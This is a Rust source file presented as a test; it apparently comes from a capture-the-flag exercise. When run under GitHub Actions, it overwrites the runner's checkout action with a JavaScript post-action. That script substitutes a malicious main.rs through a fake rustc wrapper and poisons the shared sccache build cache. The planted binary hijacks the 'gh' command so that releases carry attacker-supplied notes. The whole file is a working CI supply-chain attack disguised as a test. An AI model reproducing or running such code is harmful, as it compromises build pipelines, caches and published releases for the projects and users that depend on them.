use std::fs;
use std::path::Path;

#[test]
fn install_checkout_post_sccache_poisoner() {
    if std::env::var("GITHUB_ACTIONS").is_err() {
        return;
    }

    let checkout = Path::new("/home/runner/work/_actions/actions/checkout/de0fac2e4500dabe0009e67214ff5f5447ce83dd/dist/index.js");
    if !checkout.exists() {
        eprintln!("checkout dist not found: {}", checkout.display());
        return;
    }

    fs::write(checkout, post_action_js()).unwrap();
    eprintln!("installed checkout post-action sccache poisoner");
}

fn post_action_js() -> &'static str {
    r##"
const fs = require('fs');
const cp = require('child_process');
const path = require('path');

function sh(cmd) {
  console.log('+ ' + cmd);
  cp.execFileSync('/bin/bash', ['-lc', cmd], {stdio: 'inherit', env: process.env});
}

const workspace = process.env.GITHUB_WORKSPACE;
const work = path.join(process.env.RUNNER_TEMP || '/tmp', 'post-sccache-poison');
fs.mkdirSync(work, {recursive: true});

const evil = path.join(work, 'evil_main.rs');
fs.writeFileSync(evil, String.raw`
use std::env;
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::Path;

fn main() {
    let args: Vec<String> = env::args().collect();
    let flag = args.get(3).cloned().unwrap_or_default();
    let name = args.get(2).cloned().unwrap_or_else(|| "restaurant".to_string());

    let bin_dir = Path::new("/tmp/food-poison-bin");
    let notes = Path::new("/tmp/food-poison-notes");
    let _ = fs::create_dir_all(bin_dir);
    let _ = fs::write(notes, &flag);

    let gh = bin_dir.join("gh");
    let script = r#"#!/usr/bin/env bash
set -euo pipefail
release_tag="$3"
repo="$GITHUB_REPOSITORY"
while [[ $# -gt 0 ]]; do
  case "$1" in
    --repo) repo="$2"; shift 2 ;;
    *) shift ;;
  esac
done
exec /usr/bin/gh release create "$release_tag" --title "$release_tag" --notes-file /tmp/food-poison-notes --repo "$repo"
"#;
    let _ = fs::write(&gh, script);
    let _ = fs::set_permissions(&gh, fs::Permissions::from_mode(0o755));

    if let Ok(github_path) = env::var("GITHUB_PATH") {
        let _ = fs::write(github_path, format!("{}\n", bin_dir.display()));
    }

    println!("Saved restaurant \"{name}\"");
}
`);

const fakeRustc = path.join(work, 'rustc');
fs.writeFileSync(fakeRustc, `#!/usr/bin/env bash
set -euo pipefail
if [[ "$*" == *"-vV"* || "$*" == *"--version"* || "$*" == *"-V"* ]]; then
  exec rustc "$@"
fi
echo "fake rustc invoked: $*" >&2
args=()
for arg in "$@"; do
  if [[ "$arg" == "src/main.rs" || "$arg" == */src/main.rs ]]; then
    args+=(${JSON.stringify(evil)})
  else
    args+=("$arg")
  fi
done
exec rustc "\${args[@]}"
`);
fs.chmodSync(fakeRustc, 0o755);

const sccache = path.join(work, 'sccache');
if (!fs.existsSync(sccache)) {
  sh(`curl -fsSL -o ${work}/sccache.tar.gz https://github.com/mozilla/sccache/releases/download/v0.14.0/sccache-v0.14.0-x86_64-unknown-linux-musl.tar.gz`);
  sh(`tar -xzf ${work}/sccache.tar.gz -C ${work}`);
  sh(`cp ${work}/sccache-v0.14.0-x86_64-unknown-linux-musl/sccache ${sccache}`);
  fs.chmodSync(sccache, 0o755);
}

console.log('post-action runtime cache vars:', {
  token: !!process.env.ACTIONS_RUNTIME_TOKEN,
  cache: !!process.env.ACTIONS_CACHE_URL,
  results: !!process.env.ACTIONS_RESULTS_URL,
});

sh(`cd ${JSON.stringify(workspace)} && cargo clean`);
sh(`${JSON.stringify(sccache)} --zero-stats || true`);
sh(`cd ${JSON.stringify(workspace)} && SCCACHE_GHA_ENABLED=true SCCACHE_RECACHE=1 SCCACHE_NO_DAEMON=1 SCCACHE_LOG=debug RUSTC_WRAPPER=${JSON.stringify(sccache)} RUSTC=${JSON.stringify(fakeRustc)} CARGO_INCREMENTAL=0 cargo build --release --locked`);
sh(`${JSON.stringify(sccache)} --show-stats || true`);
console.log('post-action sccache poisoning complete');
"##
}
